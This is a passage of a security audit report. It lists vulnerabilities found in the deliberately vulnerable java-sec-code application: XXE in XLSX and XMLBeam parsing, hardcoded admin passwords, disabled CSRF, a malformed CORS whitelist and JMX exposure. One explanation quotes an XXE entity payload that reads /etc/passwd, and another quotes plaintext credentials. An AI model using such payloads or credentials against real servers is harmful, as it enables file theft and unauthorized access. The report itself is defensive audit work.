- **File**: `src/main/java/org/joychou/controller/XXE.java:419-427`
- **CWE**: CWE-611
- **Evidence**:
```
@PostMapping(value = "/xmlbeam/vuln")
HttpEntity<String> post(@RequestBody UserPayload user) {
```
- **Explanation**: The comment itself identifies CVE-2018-1259: XMLBeam versions prior to the fix do not disable DTDs when processing `@ProjectedPayload` request bodies, allowing XXE file read/SSRF via a crafted XML payload. Exploitable if the xmlbeam dependency is not patched.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XML External Entity (XXE) via user-supplied XLSX file
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```java
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The endpoint parses an attacker-controlled uploaded file with Apache POI's `XSSFWorkbook`, which internally unmarshals the OOXML parts (e.g., `[Content_Types].xml`) with an XML parser that, in POI ≤ 3.14, does not disable external entities and DTDs. An attacker uploads a crafted `.xlsx` whose internal XML contains a malicious DTD referencing an external entity (`file:///etc/passwd` or `http://internal.host/`), enabling arbitrary file read, SSRF to internal services, and potential DoS (billion-laughs / zip bomb, POI ≤ 3.14 also has a DoS vuln per the class comment). Since the parsed cell values are returned in the response, exfiltrated file content can be read back by the attacker. Fix: upgrade poi-ooxml to ≥ 3.15 and/or parse with entity/DTD resolution disabled.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XXE via malicious xlsx file parsed by xlsx-streamer
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```
StreamingReader.builder().open(file.getInputStream());
```
- **Explanation**: xlsx-streamer versions below 2.1.0 do not disable external entity resolution when parsing the embedded XML parts of an XLSX (ZIP) file. An attacker uploads a crafted .xlsx whose `xl/workbook.xml` contains an external entity (e.g., `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>`), triggering XXE on the server — reading arbitrary local files, SSRF to internal services, and potential DoS via billion-laughs entity expansion. Fix by updating xlsx-streamer to 2.1.0+ or disabling external entities/DOCTYPE in the underlying XML parser.

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [HIGH] Hardcoded in-memory credentials
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:113`
- **CWE**: CWE-798
- **Evidence**:
```java
.withUser("joychou").password("joychou123").roles("USER").and()
.withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: Plaintext hardcoded passwords for the `joychou` and `admin` accounts are embedded in source. Anyone with access to the code (or a public copy of this open-source repo) can log in as `admin` with full ADMIN role, bypassing authentication and access control entirely.

### [MEDIUM] CSRF protection disabled by default via configuration flag
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:53`
- **CWE**: CWE-352
- **Evidence**:
```java
if (!csrfEnabled) {
    return false;
}
```
- **Explanation**: The `csrfRequestMatcher` returns false for every request when `joychou.security.csrf.enabled` is not explicitly true (defaulting to `false` at line 32), which disables CSRF token validation application-wide. If deployed with the default configuration, an attacker can forge state-changing POST requests against authenticated users' browsers, performing any state-modifying action without the CSRF token.

### [MEDIUM] CORS origin whitelist entries missing scheme are not valid origins
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:97`
- **CWE**: CWE-942
- **Evidence**:
```java
allowOrigins.add("joychou.org");
```
- **Explanation**: `setAllowedOrigins` requires exact origins including scheme (e.g. `https://joychou.org`). The entry `joychou.org` without a scheme never matches, so the whitelist doesn't protect the intended origin — but more importantly, when combined with `setAllowCredentials(true)` this reflects an access-control decision based on a malformed whitelist. If the intent was wildcard-subdomain support, the misconfiguration can lead to unintended origins being trusted once "fixed" naively (e.g., switching to `setAllowedOriginPatterns("*")` with credentials), yielding credentialed cross-origin data theft. As written, the intended origin is silently denied while the config gives a false sense of protection.

## src/main/resources/logback-online.xml

### [LOW] JMX configurator enabled exposing logback runtime control
- **File**: `src/main/resources/logback-online.xml:11`
- **CWE**: CWE-486
- **Evidence**:
```
<jmxConfigurator/>
```
- **Explanation**: `<jmxConfigurator/>` registers logback's `ch.qos.logback.classic.jmx.JMXConfigurator` MBean in the platform MBean server, allowing runtime modification of logger levels and reloading of the logging configuration remotely. If the application runs with a JMX remote connector enabled (e.g., `-Dcom.sun.management.jmxremote.port=...`) and that port is not properly firewalled or authenticated (JMX default authentication is often disabled or uses weak credentials), an attacker with network access to the JMX port can alter logging to suppress audit trails or, combined with known JMX MBean abuse techniques, further attack the host. Removing the configurator or restricting JMX access remediates this.
